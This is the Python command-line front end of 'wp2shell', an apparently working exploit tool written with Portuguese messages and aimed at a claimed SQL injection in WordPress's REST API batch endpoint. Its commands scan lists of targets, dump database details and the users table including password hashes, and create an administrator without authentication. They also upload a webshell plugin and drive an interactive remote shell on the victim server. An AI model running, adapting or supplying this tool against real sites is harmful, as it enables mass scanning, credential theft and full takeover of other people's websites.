"""Command-line interface."""

from __future__ import annotations

import argparse
import os
import re
import shlex
import sys
from typing import List, Optional

from . import __version__
from .client import BatchClient, TargetError
from .exploit import PreAuthAdminCreator
from .shell import AdminSession
from .sqli import BlindSQLi, ErrorBasedSQLi, UnionSQLi
from .version import public_version_hints, version_status, wordpress_markers

try:
    import readline  # noqa: F401 - enables line editing/history for the interactive prompt
except ImportError:
    pass

_TTY = sys.stdout.isatty()

# argparse's own text (usage, help, errors) in pt-BR. argparse looks up its module-level `_`
# at call time, so swapping it is enough; anything not listed stays in English.
_ARGPARSE_PT = {
    "usage: ": "uso: ",
    "positional arguments": "argumentos posicionais",
    "options": "opções",
    "optional arguments": "opções",
    "show this help message and exit": "mostra esta ajuda e sai",
    "show program's version number and exit": "mostra a versão do programa e sai",
    "%(prog)s: error: %(message)s\n": "%(prog)s: erro: %(message)s\n",
    "the following arguments are required: %s": "os seguintes argumentos são obrigatórios: %s",
    "unrecognized arguments: %s": "argumentos não reconhecidos: %s",
    "argument %(argument_name)s: %(message)s": "argumento %(argument_name)s: %(message)s",
    "not allowed with argument %s": "não permitido junto com o argumento %s",
    "invalid choice: %(value)r (choose from %(choices)s)": "opção inválida: %(value)r (escolha entre %(choices)s)",
    "invalid %(type)s value: %(value)r": "valor %(type)s inválido: %(value)r",
    "expected one argument": "esperava um argumento",
}
argparse._ = lambda text: _ARGPARSE_PT.get(text, text)


def _paint(code: str, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _TTY else text


def info(msg: str) -> None:
    print(f"[*] {msg}")


def good(msg: str) -> None:
    print(_paint("32", f"[+] {msg}"))


def bad(msg: str) -> None:
    print(_paint("31", f"[-] {msg}"))


def warn(msg: str) -> None:
    print(_paint("33", f"[!] {msg}"))


def _progress(text: str) -> None:
    # Single updating line on a terminal; suppressed when output is piped or redirected.
    if _TTY:
        sys.stdout.write("\r\033[K    " + text)
        sys.stdout.flush()


def _clear_progress() -> None:
    if _TTY:
        sys.stdout.write("\r\033[K")
        sys.stdout.flush()


def _client(args: argparse.Namespace) -> BatchClient:
    return BatchClient(
        args.url,
        timeout=args.timeout,
        proxy=args.proxy,
    )


def _short(text: str, *, limit: int = 96) -> str:
    if len(text) <= limit:
        return text
    return text[: limit - 3] + "..."


def _print_wordpress_markers(client: BatchClient, homepage=None) -> tuple:
    markers = wordpress_markers(client, homepage)
    if markers:
        info(f"Marcadores de WordPress encontrados ({' / '.join(markers)})")
    else:
        warn("Nenhum marcador público de WordPress encontrado.")
    return markers


def _print_version_hints(client: BatchClient, homepage=None) -> tuple:
    hints = public_version_hints(client, homepage)
    if not hints:
        warn("Nenhuma pista pública da versão do WordPress encontrada.")
        return hints

    info("Pistas públicas da versão do WordPress:")
    for hint in hints:
        line = (
            f"    - {hint.version} via {hint.source} "
            f"({version_status(hint.version)}) - {_short(hint.detail)}"
        )
        print(_paint("33", line) if hint.affected else _paint("32", line))
    if any(hint.affected for hint in hints):
        warn("Uma pista pública de versão cai na faixa afetada pelo wp2shell; verifique internamente ou confirme com autorização.")
    return hints


# -- commands ---------------------------------------------------------------


_URL_RE = re.compile(r"https?://\S+$", re.IGNORECASE)
# A bare host: a domain-with-TLD or an IPv4, with an optional :port and /path, no scheme, no spaces.
_HOST_RE = re.compile(
    r"^(?:(?:[A-Za-z0-9_-]+\.)+[A-Za-z]{2,}|(?:\d{1,3}\.){3}\d{1,3})(?::\d{1,5})?(?:/\S*)?$"
)


def _as_target(line: str) -> Optional[str]:
    """Return a scannable base URL for one input line, or None if it is not a URL or host.

    A line already carrying an http(s):// scheme is used as-is; a bare host (``example.com``,
    ``10.0.0.1:8443``, ``host/path``) is prefixed with ``https://``. Blank lines, comments (#...),
    wildcards and anything else are skipped.
    """
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if _URL_RE.match(line):
        return line
    if _HOST_RE.match(line):
        return "https://" + line
    return None


def _resolve_targets(value: str) -> List[str]:
    """Resolve the check target(s): a single URL/host, or the URLs/hosts listed in a file.

    Bare hosts are scanned over https://. A file may mix URLs and hosts, one per line; blank lines,
    comments (#...) and non-target lines (wildcards, prose, ...) are ignored. A file with no
    scannable target is rejected.
    """
    if not os.path.isfile(value):
        target = _as_target(value)
        if target:
            return [target]
        raise ValueError(f"{value!r} não é uma URL, um host nem um arquivo de alvos")
    targets: List[str] = []
    seen = set()
    with open(value, encoding="utf-8", errors="replace") as handle:
        for line in handle:
            target = _as_target(line)
            if target and target not in seen:
                seen.add(target)
                targets.append(target)
    if not targets:
        raise ValueError(f"{value}: nenhuma URL ou host válido no arquivo")
    return targets


def cmd_check(args: argparse.Namespace) -> int:
    try:
        targets = _resolve_targets(args.url)
    except ValueError as exc:
        bad(str(exc))
        return 2
    if len(targets) == 1:
        return _check_one(targets[0], args)

    info(f"Varrendo {len(targets)} alvos de {args.url}")
    vulnerable = 0
    for index, url in enumerate(targets, start=1):
        print()
        info(f"[{index}/{len(targets)}] {url}")
        try:
            rc = _check_one(url, args)
        except TargetError as exc:
            bad(str(exc))
            rc = 1
        if rc == 0:
            vulnerable += 1
    print()
    (good if vulnerable else info)(f"Varredura concluída: {vulnerable}/{len(targets)} vulneráveis.")
    return 0 if vulnerable else 2


def _batch_status_reason(status: int) -> str:
    """Reason a batch response wasn't 207, for the statuses WordPress actually documents for a
    restricted/absent REST route (reads as 'is {reason}'). Any other status stays neutral -- the raw
    code is always printed alongside -- rather than asserting an unverified interpretation.
    """
    if status == 401:
        return "protegido por autenticação"  # WP rest_not_logged_in
    if status == 403:
        return "bloqueado (WAF, regra de edge ou restrição da REST)"  # WP rest_disabled, or an edge WAF
    if status == 404:
        return "inexistente"  # WP rest_no_route
    return "indisponível"


def _check_one(url: str, args: argparse.Namespace) -> int:
    # Only --confirm-sqli's timing probe sleeps server-side and needs the +10 floor; a plain scan
    # honors --timeout directly, so a low value skips dead hosts fast.
    timeout = max(args.timeout, args.sleep + 10) if args.confirm_sqli else args.timeout
    client = BatchClient(url, timeout=timeout, proxy=args.proxy)
    # Reachability gate, reusing the homepage the markers/version stages need: a dead host fails
    # here after one timeout instead of on every probe.
    try:
        homepage = client.get("/")
    except TargetError as exc:
        bad(str(exc))
        return 1
    wp_markers = _print_wordpress_markers(client, homepage)
    hints = _print_version_hints(client, homepage)

    probe = client.marker_probe()
    if probe.status != 207:
        # A patched WordPress still answers 207 (below); a non-207 means no batch endpoint here --
        # only call it WordPress if a marker/hint did.
        reason = _batch_status_reason(probe.status)
        if wp_markers or hints:
            bad(f"O endpoint batch respondeu HTTP {probe.status} (não 207) — WordPress detectado, mas o "
                f"endpoint batch está {reason}.")
        else:
            bad(f"O endpoint batch respondeu HTTP {probe.status} (não 207), sem marcadores nem pistas de "
                f"versão do WordPress; endpoint batch {reason} — provavelmente não é WordPress.")
        return 1
    markers = client.batch_marker_codes(probe)
    if markers:
        info(f"Probe batch -> HTTP 207; marcadores encontrados: {', '.join(markers)}")
    else:
        good("Endpoint batch acessível e sem autenticação (HTTP 207).")

    route_confusion = client.has_route_confusion_markers(probe)
    if route_confusion:
        good("VULNERÁVEL — route confusion no batch detectada.")
        if not args.confirm_sqli:
            info("Confirmação de SQLi não enviada; use --confirm-sqli para o probe ativo de SQLi.")
            return 0
    elif not args.confirm_sqli:
        bad("Padrão de route confusion não detectado.")
        if any(hint.affected for hint in hints):
            warn("A versão sugere exposição, mas o probe batch não mostrou comportamento vulnerável.")
        return 2

    union = UnionSQLi(client)
    if union.available():
        good("SQLi confirmada — a leitura UNION com post forjado retornou dados.")
        return 0
    info("Confirmação por UNION indisponível; usando confirmação por tempo.")

    result = BlindSQLi(client, sleep=args.sleep).confirm_timing(samples=args.samples)
    if args.samples > 1:
        details = ", ".join(
            f"{base:.2f}s->{delay:.2f}s" for base, delay in result.samples
        )
        info(f"Amostras de tempo: {details}")
        info(f"Delta mediano {result.delta:.2f}s; limiar {result.threshold:.2f}s.")
    if result.confirmed:
        good(f"SQLi por tempo confirmada — base {result.baseline:.2f}s, injetada {result.delayed:.2f}s.")
        return 0
    if route_confusion:
        warn(
            f"SQLi por tempo não confirmada — base {result.baseline:.2f}s, injetada "
            f"{result.delayed:.2f}s; o padrão de route confusion continua detectado."
        )
        warn("Um WAF ou regra de edge pode estar filtrando o payload de SQLi; o bug de route confusion parece presente.")
        return 0
    bad(f"Não confirmada por tempo — base {result.baseline:.2f}s, injetada {result.delayed:.2f}s.")
    warn("Pode ser um alvo corrigido, ou um WAF/regra de edge filtrando o payload de SQLi.")
    if any(hint.affected for hint in hints):
        warn("A versão sugere exposição, mas o payload de tempo não executou ou foi bloqueado.")
    return 2


def _reader(args: argparse.Namespace, client: BatchClient):
    """Pick the extraction technique.

    auto prefers the fastest in-band method that works: UNION (one request per value, forges a fake
    WP_Post), then error-based (needs reflected DB errors), then blind binary search.
    """
    if args.technique in ("auto", "union"):
        union = UnionSQLi(client)
        if union.available():
            good("Extração por UNION disponível (in-band, uma requisição por valor) — usando.")
            return union
        if args.technique == "union":
            bad("Extração por UNION pedida, mas o post forjado não foi refletido.")
            return None
        info("Extração por UNION indisponível; tentando por erro.")
    if args.technique in ("auto", "error"):
        error_based = ErrorBasedSQLi(client)
        if error_based.available():
            good("Extração por erro disponível (o alvo exibe erros do banco) — usando.")
            return error_based
        if args.technique == "error":
            bad("Extração por erro pedida, mas o alvo não exibe erros do banco.")
            return None
        info("O alvo não exibe erros do banco; usando extração cega.")
    return BlindSQLi(client)


def cmd_read(args: argparse.Namespace) -> int:
    client = _client(args)
    sqli = _reader(args, client)
    if sqli is None:
        return 2

    if args.query:
        info(f"Lendo: {args.query}")
        value = sqli.extract(args.query, max_length=args.max_length, on_char=_progress)
        _clear_progress()
        good(f"Resultado: {value}")
    elif args.preset == "fingerprint":
        for label, expr in (
            ("Versão do MySQL", "SELECT @@version"),
            ("Usuário do banco", "SELECT CURRENT_USER()"),
            ("Nome do banco", "SELECT DATABASE()"),
        ):
            good(f"{label}: {sqli.extract(expr, max_length=args.max_length)}")
    elif args.preset == "users":
        table = f"{args.prefix}users"
        total = sqli.integer(f"SELECT COUNT(*) FROM {table}")
        info(f"{total} usuário(s) em {table}.")
        for offset in range(total):
            row = sqli.extract(
                f"SELECT CONCAT_WS(0x7c, ID, user_login, user_pass) "
                f"FROM {table} ORDER BY ID LIMIT {offset},1",
                max_length=args.max_length,
                on_char=_progress,
            )
            _clear_progress()
            good(row)

    info(f"{sqli.requests} requisição(ões) enviada(s).")
    return 0


_CWD_MARK = "__wp2shellcwd__"  # shell-metacharacter-free so it survives the remote shell


def _repl(session: AdminSession, path: str) -> None:
    """A minimal interactive prompt piping each line through the webshell.

    Commands are stateless server-side, so the working directory is tracked client-side and
    re-applied to each command (which makes `cd` behave as expected).
    """
    pwd = session.run(path, "pwd")
    if pwd is None:
        bad("a webshell não está respondendo; saindo do modo interativo.")
        return
    cwd = pwd.strip() or "/"
    info("Shell interativo — digite comandos; 'exit' ou Ctrl-D para sair.")
    while True:
        try:
            line = input(_paint("36", f"{cwd} $ "))
        except (EOFError, KeyboardInterrupt):
            print()
            return
        command = line.strip()
        if not command:
            continue
        if command in ("exit", "quit"):
            return
        out = session.run(
            path, f"cd {shlex.quote(cwd)} 2>/dev/null; {command}; printf '{_CWD_MARK}%s' \"$(pwd)\""
        )
        if out is None:
            bad("sem resposta da webshell")
            continue
        body, marker, tail = out.rpartition(_CWD_MARK)
        if marker:
            cwd = tail.strip() or cwd
            out = body
        out = out.rstrip("\n")
        if out:
            print(out)


def cmd_shell(args: argparse.Namespace) -> int:
    if not args.cmd and not args.interactive:
        bad("informe --cmd ou --interactive")
        return 2
    if bool(args.user) != bool(args.password):
        bad("informe --user e --password juntos, ou omita os dois para usar a ponte pré-autenticação")
        return 2

    warn("Isto envia ao alvo um plugin com uma webshell.")

    generated_admin = None
    username, password = args.user, args.password
    if username is None:
        warn("Nenhuma credencial informada; tentando criar um administrador sem autenticação.")
        creator = PreAuthAdminCreator(
            args.url,
            timeout=args.timeout,
            proxy=args.proxy,
        )
        info("Criando administrador pela ponte SQLi -> customizer...")
        generated_admin = creator.create_admin()
        username, password = generated_admin.username, generated_admin.password
        good(f"Administrador criado: {username}")
        good(f"    e-mail:   {generated_admin.email}")
        good(f"    senha:    {password}")

    session = AdminSession(args.url, timeout=args.timeout, proxy=args.proxy)

    info(f"Autenticando como {username!r}...")
    if not session.login(username, password):
        bad("Falha no login.")
        if generated_admin:
            warn("O admin gerado existe no alvo, mas o login automático foi bloqueado (ex.: 403 de um WAF/regra de edge).")
            warn(f"Entre manualmente com:  {username} / {password}")
            warn("Ele não é removido automaticamente (nenhuma sessão de shell iniciada) — apague a conta quando terminar.")
        return 1
    good("Autenticado.")

    info("Instalando o plugin da webshell...")
    try:
        path = session.deploy_webshell()
    except Exception as exc:  # noqa: BLE001 - the upload can 500 (e.g. unwritable uploads dir)
        bad(f"Falha ao instalar a webshell: {exc}")
        if generated_admin:
            # No webshell was deployed, so there is no remote primitive to delete the admin
            # with (delete_user_with_shell needs the plugin). Warn loudly instead of leaking it.
            warn("O administrador gerado existe no alvo, mas nenhuma webshell foi instalada para removê-lo.")
            warn(f"Apague a conta manualmente:  {username} / {password}")
        return 1
    good(f"Webshell: {args.url.rstrip('/')}{path}")

    rc = 0
    try:
        if args.cmd:
            output = session.run(path, args.cmd)
            if output is None:
                bad("Sem saída — o upload provavelmente falhou (nonce/permissões) ou o plugin não é servido pela web.")
                rc = 1
            else:
                print()
                print(output.rstrip("\n"))
                print()

        if args.interactive:
            _repl(session, path)
    finally:
        if generated_admin:
            info("Apagando o administrador gerado...")
            try:
                removed_admin = session.delete_user_with_shell(
                    path,
                    generated_admin.username,
                    reassign_to=generated_admin.source_admin_id,
                )
            except Exception:  # noqa: BLE001 - continue to remove the webshell.
                removed_admin = False
            if removed_admin:
                good("Administrador gerado removido do alvo.")
            else:
                bad(f"Falha ao remover o administrador gerado: {generated_admin.username}:{generated_admin.password}")
                rc = 1

        info("Limpando a webshell...")
        try:
            removed = session.cleanup(path)
        except Exception as exc:  # noqa: BLE001 - cleanup must not hide the original failure
            bad(f"Falha ao limpar a webshell ({exc}).")
            rc = 1
        else:
            if removed:
                good("Webshell removida do alvo.")
            else:
                bad("Falha ao limpar a webshell.")
                rc = 1
    return rc


# -- parser -----------------------------------------------------------------


def _add_common(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("url", help="URL base do alvo, ex.: http://alvo")
    parser.add_argument("--timeout", type=float, default=15.0, help="timeout das requisições em segundos (padrão: 15)")
    parser.add_argument("--proxy", help="proxy HTTP, ex.: http://127.0.0.1:8080")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="wp2shell",
        description="PoC do wp2shell: SQLi via route confusion no batch da REST API do WordPress.",
    )
    parser.add_argument("--version", action="version", version=f"wp2shell {__version__}",
                        help="mostra a versão do programa e sai")
    sub = parser.add_subparsers(dest="command", required=True)

    check = sub.add_parser(
        "check",
        help="confirma a vulnerabilidade numa URL, ou varre um arquivo de URLs (não destrutivo)",
    )
    _add_common(check)
    check.add_argument(
        "--sleep",
        type=float,
        default=3.0,
        help="atraso SQL usado na confirmação por tempo do --confirm-sqli (padrão: 3)",
    )
    check.add_argument(
        "--samples",
        type=int,
        default=3,
        help="pares de medição base/atrasada usados na confirmação por tempo do --confirm-sqli (padrão: 3)",
    )
    check.add_argument(
        "--confirm-sqli",
        action="store_true",
        help="envia também um payload ativo de confirmação de SQLi",
    )
    check.set_defaults(func=cmd_check)

    read = sub.add_parser("read", help="lê dados do banco via SQL injection")
    _add_common(read)
    group = read.add_mutually_exclusive_group()
    group.add_argument(
        "--preset",
        choices=("fingerprint", "users"),
        default="fingerprint",
        help="fingerprint (versão/usuário/banco) ou users (logins e hashes de senha)",
    )
    group.add_argument("--query", help='expressão SQL escalar a ler, ex.: "SELECT @@version"')
    read.add_argument("--prefix", default="wp_", help="prefixo das tabelas do banco (padrão: wp_)")
    read.add_argument("--max-length", type=int, default=128, help="máximo de caracteres por valor")
    read.add_argument(
        "--technique",
        choices=("auto", "union", "blind", "error"),
        default="auto",
        help="técnica de extração: auto (union -> error -> blind), union (in-band, forja um "
        "WP_Post falso; uma requisição por valor), error (in-band, precisa de erros do banco visíveis) "
        "ou blind (bit a bit, booleana/por tempo)",
    )
    read.set_defaults(func=cmd_read)

    shell = sub.add_parser("shell", help="shell via plugin; com credenciais ou pela ponte pré-autenticação")
    _add_common(shell)
    shell.add_argument("--user", help="usuário admin; omita junto com --password para usar a ponte pré-autenticação")
    shell.add_argument("--password", help="senha do admin; omita junto com --user para usar a ponte pré-autenticação")
    shell.add_argument("--cmd", help="comando a executar no alvo (omita ao usar --interactive)")
    shell.add_argument("-i", "--interactive", action="store_true",
                       help="abre um shell interativo depois de instalar")
    shell.set_defaults(func=cmd_shell)

    return parser


def main(argv: Optional[list] = None) -> int:
    args = build_parser().parse_args(argv)
    try:
        return args.func(args)
    except KeyboardInterrupt:
        return 130
    except Exception as exc:  # noqa: BLE001 - surface a clean message, not a traceback
        bad(str(exc))
        return 1
